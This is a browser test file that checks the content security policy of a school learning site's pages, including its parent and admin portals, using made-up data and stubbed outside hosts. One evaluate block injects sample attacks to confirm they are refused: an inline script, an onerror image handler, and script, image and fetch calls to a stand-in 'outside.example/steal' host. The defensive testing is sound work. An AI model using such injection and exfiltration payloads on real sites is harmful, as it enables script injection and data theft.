// The published pages in a real browser: normal use breaks no rule, and injected code or outside connections are refused.
// Every outside address is answered here by a stand-in, so nothing reaches Supabase or Cloudflare. Made-up data only.
import assert from 'node:assert/strict'; import { createRequire } from 'node:module'; import { serve } from './staging-server.mjs';
const { chromium } = createRequire(import.meta.url)('playwright'), site = await serve('.'), db = 'https://cossjxrtskwjpywbwcxk.supabase.co';
const browser = await chromium.launch(process.env.HH_BROWSER_CHANNEL ? { channel: process.env.HH_BROWSER_CHANNEL } : {});
const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };
const user = { id: '11111111-1111-4111-8111-111111111111', aud: 'authenticated', role: 'authenticated', email: 'organizer@example.invalid', app_metadata: {}, user_metadata: {}, factors: [{ id: 'f1', factor_type: 'totp', status: 'verified' }] };
const b64 = o => Buffer.from(JSON.stringify(o)).toString('base64url'), exp = Math.floor(Date.now() / 1000) + 3600, jwt = `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64({ sub: user.id, exp, aal: 'aal2', amr: [], session_id: 's' })}.c2lnbmF0dXJl`;
const answers = { ewket_registration_status: true, ewket_my_students: [], ewket_notice_status: { current: 'parent-notice-v3', accepted: true }, ewket_admin_status: true, ewket_admin_students: [], ewket_admin_student_name: { student_id: 'EW001', real_name: 'Fictional Child', nickname: 'Fox', grade: '3', public_recognition_consent: false } };
async function open(page, { admin } = {}) {
  const ctx = await browser.newContext(); const broken = [], outside = [];
  await ctx.exposeFunction('noteBroken', v => broken.push(v));
  await ctx.addInitScript(() => { addEventListener('securitypolicyviolation', e => window.noteBroken(`${e.effectiveDirective} ${e.blockedURI}`)); window.printed = 0; window.print = () => { (window.opener || window).printed = ((window.opener || window).printed || 0) + 1; }; });
  if (admin) await ctx.addInitScript(s => { try { sessionStorage.setItem('ewket-admin-session', s); } catch { /* blank page */ } }, JSON.stringify({ access_token: jwt, refresh_token: 'r', token_type: 'bearer', expires_in: 3600, expires_at: exp, user }));
  await ctx.route(u => /^https?:/.test(u.href) && !u.href.startsWith(site.url), r => { const u = new URL(r.request().url()); outside.push(u.origin);
    if (u.host === 'challenges.cloudflare.com') return r.fulfill({ contentType: 'text/javascript', body: 'window.turnstile={render:()=>{window.humanCheckRan=true;return"t"},reset(){},remove(){}}' });
    if (u.origin !== db) return r.fulfill({ headers: cors, contentType: 'text/javascript', body: 'window.outsideRan=true' });
    if (u.pathname.endsWith('/user')) return r.fulfill({ headers: cors, json: user });
    const n = u.pathname.split('/').pop(); return r.fulfill({ headers: cors, json: n in answers ? answers[n] : {} }); });
  const p = await ctx.newPage(); p.setDefaultTimeout(8000); await p.goto(`${site.url}/${page}`); return { p, ctx, broken, outside };
}
let done = 0; const ok = m => { done++; console.log('ok ' + m); };
try {
  await Promise.all([['index.html', '#learn', '.learner-bar'], ['learning-center.html', '', '.learner-bar'], ['skills.html', '', 'main'], ['parent-portal.html', '', '.portal-steps'], ['admin.html', '', 'form'], ['privacy.html', '', 'h1']].map(async ([page, hash, ready]) => {
    const { p, ctx, broken } = await open(page + hash); await p.locator(ready).first().waitFor({ state: 'attached' }); await p.waitForTimeout(300);
    assert.deepEqual(broken, [], page + ' works without breaking its policy');
    if (/portal|admin/.test(page)) assert.ok(await p.evaluate(() => window.humanCheckRan), page + ' still loads the human check');
    // Page-level code that an attacker might slip in: inline script, inline handler, outside script, outside connection, outside picture.
    const ran = await p.evaluate(async () => { const s = document.createElement('script'); s.textContent = 'window.injected=1'; document.body.append(s); const d = document.createElement('div'); d.innerHTML = '<img src="x:" onerror="window.injected=2">'; document.body.append(d);
      const o = document.createElement('script'); o.src = 'https://outside.example/x.js'; document.body.append(o); const i = new Image(); i.src = 'https://outside.example/steal?d=1'; const sent = await fetch('https://outside.example/steal').then(() => true, () => false); await new Promise(r => setTimeout(r, 200)); return { injected: window.injected ?? null, outside: window.outsideRan ?? null, sent }; });
    assert.deepEqual(ran, { injected: null, outside: null, sent: false }, page + ' refuses injected code');
    assert.ok(broken.length >= 3, page + ' reported the refusals'); await ctx.close(); ok(page + ': works, and refuses injected code and outside connections');
  }));
  { // The organizer's certificate still prints from its own window.
    const { p, ctx, broken } = await open('admin.html', { admin: true });
    await p.getByRole('button', { name: 'Show name' }).waitFor().catch(async () => { throw Error(await p.locator('main').innerText()); });
    await p.getByLabel('EW number', { exact: true }).fill('EW001'); await p.getByRole('button', { name: 'Show name' }).click();
    const [w] = await Promise.all([ctx.waitForEvent('page'), p.getByRole('button', { name: 'Print certificate' }).click()]);
    await w.getByText('Fictional Child').waitFor(); await p.waitForFunction(() => window.printed === 1); assert.deepEqual(broken, []); await ctx.close(); ok('certificate window opens and asks to print once');
  }
  console.log(`${done} of 7 page safety checks passed`);
} finally { await browser.close(); site.close(); }
